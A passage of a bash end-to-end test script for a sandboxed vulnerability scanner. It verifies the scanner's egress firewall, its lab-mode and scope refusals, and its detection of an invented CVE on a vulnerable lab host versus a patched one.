  r=$(docker run --rm --network none --entrypoint sh -v momus-e2e-nolab-pub:/p:ro momus-scanner -c 'cat /p/status/e2e-nocap.json 2>/dev/null'); [ -n "$r" ] && break; sleep 1; done
check "8 lab fields without lab mode: the job is rejected" "$(printf '%s' "$r" | grep -q '"state": "rejected"' && printf '%s' "$r" | grep -q 'not started in lab mode'; echo $?)" "$r"
# the exit status of the grep just before it, inverted: no match must be found
# shellcheck disable=SC2181
check "8 lab fields without lab mode: nothing ran" "$(docker exec -u 10001 momus-e2e-nolab sh -c 'ls /var/lib/scan/runs 2>/dev/null' | grep -q .; [ $? -ne 0 ]; echo $?)"
docker logs momus-e2e-nolab >"$WORK/nolab.log" 2>&1
check "7 control: the same container with NET_ADMIN starts (firewall verified, no lab range)" \
  "$(grep -Eq 'egress firewall installed and verified \(IPv4 [0-9]+ rules, IPv6 [0-9]+ rules\)' "$WORK/nolab.log"; echo $?)" "$(grep -E 'egress firewall|FATAL' "$WORK/nolab.log" | tail -2)"

echo "== 7b. firewall details: a non-global resolver from the DNS configuration is warned about"
printf 'nameserver 127.0.0.11\n# ExtServers: [10.20.30.40]\n' > "$WORK/resolv.conf"
docker run -d --name momus-e2e-resolver --network none --cap-drop ALL --cap-add NET_ADMIN --cap-add SETUID --cap-add SETGID --cap-add SETPCAP \
  --security-opt no-new-privileges:true -v "$WORK/resolv.conf:/etc/resolv.conf:ro" momus-scanner >/dev/null
for _ in $(seq 1 30); do docker logs momus-e2e-resolver 2>&1 | grep -q 'runner: started' && break; sleep 1; done
docker logs momus-e2e-resolver >"$WORK/resolver.log" 2>&1
rules6=$(docker exec -u 0 momus-e2e-resolver ip6tables -w 5 -S MOMUS_EGRESS | grep -c 'icmpv6-type')
nd_any=$(docker exec -u 0 momus-e2e-resolver ip6tables -w 5 -S MOMUS_EGRESS | grep 'icmpv6-type' | grep -vcE ' -d (fe80::/10|ff02::/16) ')
docker rm -f momus-e2e-resolver >/dev/null 2>&1
check "7b the entrypoint warns that resolver 10.20.30.40 is reachable on port 53 only, and still starts" \
  "$(grep -q 'WARNING: resolver 10.20.30.40 .*private address.*reachable on port 53 only' "$WORK/resolver.log" && grep -q 'egress firewall installed and verified' "$WORK/resolver.log"; echo $?)" "$(grep -iE 'resolver|FATAL' "$WORK/resolver.log")"
check "7b IPv6 neighbour discovery is allowed only to fe80::/10 and ff02::/16 ($rules6 rules, $nd_any without that destination)" \
  "$([ "$rules6" = 6 ] && [ "$nd_any" = 0 ]; echo $?)"

echo "== 11. targeted checks (cve-check): a confirmed finding on the vulnerable site, none on the patched one, refusals send nothing"
# two lab sites report the same PHP version; only vulnerable.demo.test serves the marker of the lab's detection template
# for the invented CVE-2099-109618 (demo/templates/, mounted only in lab mode)
LAB2=(--lab-target vulnerable.demo.test --lab-target patched.demo.test --lab-cidr "$LAB_CIDR" --rate-profile fast
      --approved-host vulnerable.demo.test --approved-host patched.demo.test)
snap_query(){ # snap_query SQL [ARG...] -> rows of the newest published snapshot, one per line, fields joined by "|"
  docker run --rm --network none --user 10001:10001 --entrypoint python3 -v "${PROJECT}_published:/p:ro" momus-scanner -I -B -c '
import json, sqlite3, sys
latest = json.load(open("/p/snapshots/latest.json"))
db = sqlite3.connect("file:/p/snapshots/" + latest["file"] + "?mode=ro", uri=True)
for row in db.execute(sys.argv[1], sys.argv[2:]):
    print("|".join("" if v is None else str(v) for v in row))' "$@"
}
access_lines(){ docker logs "$PROJECT-demo-target-1" 2>&1 | grep -c '^access ' || true; }
jc submit inventory --id e2e-chk-inv "${LAB2[@]}" >/dev/null
jc wait e2e-chk-inv --timeout 900 --quiet >/dev/null; check "11 an inventory of the two check sites ends done" $?
jc submit full --id e2e-chk-full "${LAB2[@]}" >/dev/null
jc wait e2e-chk-full --timeout 2400 --quiet >"$WORK/chk-full.json"; check "11 a full run of the two check sites ends done" $? "$(grep -E '"state"|reason' "$WORK/chk-full.json")"
# the full run's stack pass ran the lab's template on both sites (both report PHP): a finding on the vulnerable site only
f=$(snap_query "SELECT f.status, r.kind, f.last_seen_run FROM findings f JOIN runs r ON r.run_id=f.last_seen_run WHERE f.hostname=? AND (','||f.cve_ids||',') LIKE ?" vulnerable.demo.test '%,CVE-2099-109618,%')
n=$(snap_query "SELECT COUNT(*) FROM findings WHERE hostname=? AND (','||cve_ids||',') LIKE ?" patched.demo.test '%,CVE-2099-109618,%')
st=$(docker exec -u 10001 "$SCN" python3 -I -B -c '
import json
d = "/var/lib/scan/runs/e2e-chk-full/"
p = json.load(open(d + "stack_plan.json"))
lab = [c["hosts"] for c in p["calls"] if "CVE-2099-109618" in c["template_ids"]]
host = lambda r: str(r.get("host") or "").split("://")[-1].split("/")[0].split(":")[0]
recs = [json.loads(l) for l in open(d + "nuclei_stack.jsonl") if l.strip()]
hits = sorted({host(r) for r in recs if r.get("template-id") == "CVE-2099-109618"})
print(json.dumps({"ran_on": sorted(h for hs in lab for h in hs), "matched": hits}))' 2>&1)
check "11 the full run's stack pass ran the lab template on both sites and it matched on the vulnerable one only ($st)" \
  "$([ "$st" = '{"ran_on": ["patched.demo.test", "vulnerable.demo.test"], "matched": ["vulnerable.demo.test"]}' ]; echo $?)"
check "11 with no cve-check yet, the snapshot holds an open finding for CVE-2099-109618 on vulnerable.demo.test from the full run, none on patched.demo.test ($f; patched $n)" \
  "$([ "$f" = "open|full|e2e-chk-full" ] && [ "$n" = 0 ]; echo $?)"
check "11 the scanner published its template index with the lab's invented CVE id (lab mode)" \
  "$(docker exec -u 10001 "$SCN" python3 -I -B -c 'import json; d=json.load(open("/srv/published/templates/index.json")); assert {"id": "CVE-2099-109618", "checks": 1, "profile": "safe"} in d["cves"]'; echo $?)"
# the lab's ids are invented: no template of the pinned set baked into the image declares one
baked=$(docker exec -u 10001 "$SCN" python3 -I -B -c '
import sys; sys.path.insert(0, "/app/scanner/pipeline")
import template_index as T
ix = T.load_index("/home/scanner/.local/nuclei-templates")
lab = {"CVE-2099-109618", "CVE-2099-109619"}
print(len(ix["templates"]), sum(1 for t in ix["templates"] if lab & set(t["cves"])))' 2>&1)
check "11 the pinned set's baked index ($baked: templates indexed, templates declaring a lab id) has no check for a lab id" \
  "$(printf '%s' "$baked" | grep -Eq '^[0-9]{4,} 0$'; echo $?)"
jc submit cve-check --id e2e-chk-vuln "${LAB2[@]}" --cve CVE-2099-109618 --check-host vulnerable.demo.test >/dev/null
jc wait e2e-chk-vuln --timeout 900 --quiet >"$WORK/chk-vuln.json"; check "11 a cve-check of the vulnerable site ends done" $? "$(grep -E '"state"|reason' "$WORK/chk-vuln.json")"
res=$(status_field e2e-chk-vuln cve_check)
check "11 its status: 1 template file ran and the host (position 0) matched it ($res)" \
  "$(printf '%s' "$res" | grep -q "'templates': 1" && printf '%s' "$res" | grep -q "'matched': \[0\]" && printf '%s' "$res" | grep -q "'index': 0, 'outcome': 'matched'"; echo $?)"
tpl=$(docker exec -u 10001 "$SCN" cat /var/lib/scan/runs/e2e-chk-vuln/cve_templates.txt 2>&1)
check "11 in the lab job exactly one template file ran for the lab id: the lab's own ($tpl)" \
  "$([ "$tpl" = /opt/lab-templates/http/cves/2099/CVE-2099-109618.yaml ]; echo $?)"
f=$(snap_query "SELECT f.status, o.confidence, r.kind FROM findings f JOIN finding_observations o ON o.finding_key=f.finding_key AND o.run_id=f.last_seen_run JOIN runs r ON r.run_id=f.last_seen_run WHERE f.hostname=? AND (','||f.cve_ids||',') LIKE ?" vulnerable.demo.test '%,CVE-2099-109618,%')
check "11 the snapshot holds an open finding for CVE-2099-109618 on vulnerable.demo.test, confirmed, from the cve-check run ($f)" \
  "$(printf '%s' "$f" | grep -Eq '^open\|confirmed\|cve-check$'; echo $?)"
jc submit cve-check --id e2e-chk-patched "${LAB2[@]}" --cve CVE-2099-109618 --check-host patched.demo.test >/dev/null
jc wait e2e-chk-patched --timeout 900 --quiet >/dev/null; check "11 a cve-check of the patched site ends done" $?
res=$(status_field e2e-chk-patched cve_check)
check "11 its status: the template ran and did not match; the host was not observed ($res)" \
  "$(printf '%s' "$res" | grep -q "'templates': 1" && printf '%s' "$res" | grep -q "'matched': \[\]" && printf '%s' "$res" | grep -q "'outcome': 'not observed'"; echo $?)"
n=$(snap_query "SELECT COUNT(*) FROM findings WHERE hostname=? AND (','||cve_ids||',') LIKE ?" patched.demo.test '%,CVE-2099-109618,%')
v=$(snap_query "SELECT status FROM findings WHERE hostname=? AND (','||cve_ids||',') LIKE ?" vulnerable.demo.test '%,CVE-2099-109618,%')
check "11 no finding on the patched site; the vulnerable site's finding stays open (patched $n, vulnerable $v)" \
  "$([ "$n" = 0 ] && [ "$v" = open ]; echo $?)"
a0=$(access_lines)
jc submit cve-check --id e2e-chk-noindex "${LAB2[@]}" --cve CVE-2099-0001 --check-host vulnerable.demo.test >/dev/null
jc wait e2e-chk-noindex --timeout 300 --quiet >/dev/null
s=$(status_field e2e-chk-noindex state); r=$(status_field e2e-chk-noindex reason)
check "11 a cve-check naming an id outside the index is rejected ($r)" "$([ "$s" = rejected ] && [[ "$r" == *"no check in the current template set"* ]]; echo $?)" "state=$s"
jc submit cve-check --id e2e-chk-scope --lab-target vulnerable.demo.test --lab-cidr "$LAB_CIDR" --cve CVE-2099-109618 --check-host patched.demo.test >/dev/null
jc wait e2e-chk-scope --timeout 300 --quiet >/dev/null
s=$(status_field e2e-chk-scope state); r=$(status_field e2e-chk-scope reason)
check "11 a cve-check naming a host outside the scope is rejected ($r)" "$([ "$s" = rejected ] && [[ "$r" == *"outside the approved scope"* ]]; echo $?)" "state=$s"
sleep 2; a1=$(access_lines)
check "11 the demo target's access log shows no request during the two refused jobs ($a0 lines before, $a1 after)" \
  "$([ "$a0" -gt 0 ] && [ "$a0" = "$a1" ]; echo $?)"

echo "== 10. tear down"
cleanup; trap - EXIT
left=$(docker ps -a --format '{{.Names}}' | grep -E "^($PROJECT-|momus-e2e-)"; docker volume ls -q | grep -E "^(${PROJECT}_|momus-e2e-)"; docker network ls --format '{{.Name}}' | grep -E "^(${PROJECT}_|momus-e2e-)")
check "10 no container, volume or network from this test is left" "$([ -z "$left" ]; echo $?)" "$left"

echo "SUMMARY: $PASS passed, $FAIL failed"
[ "$FAIL" -eq 0 ]
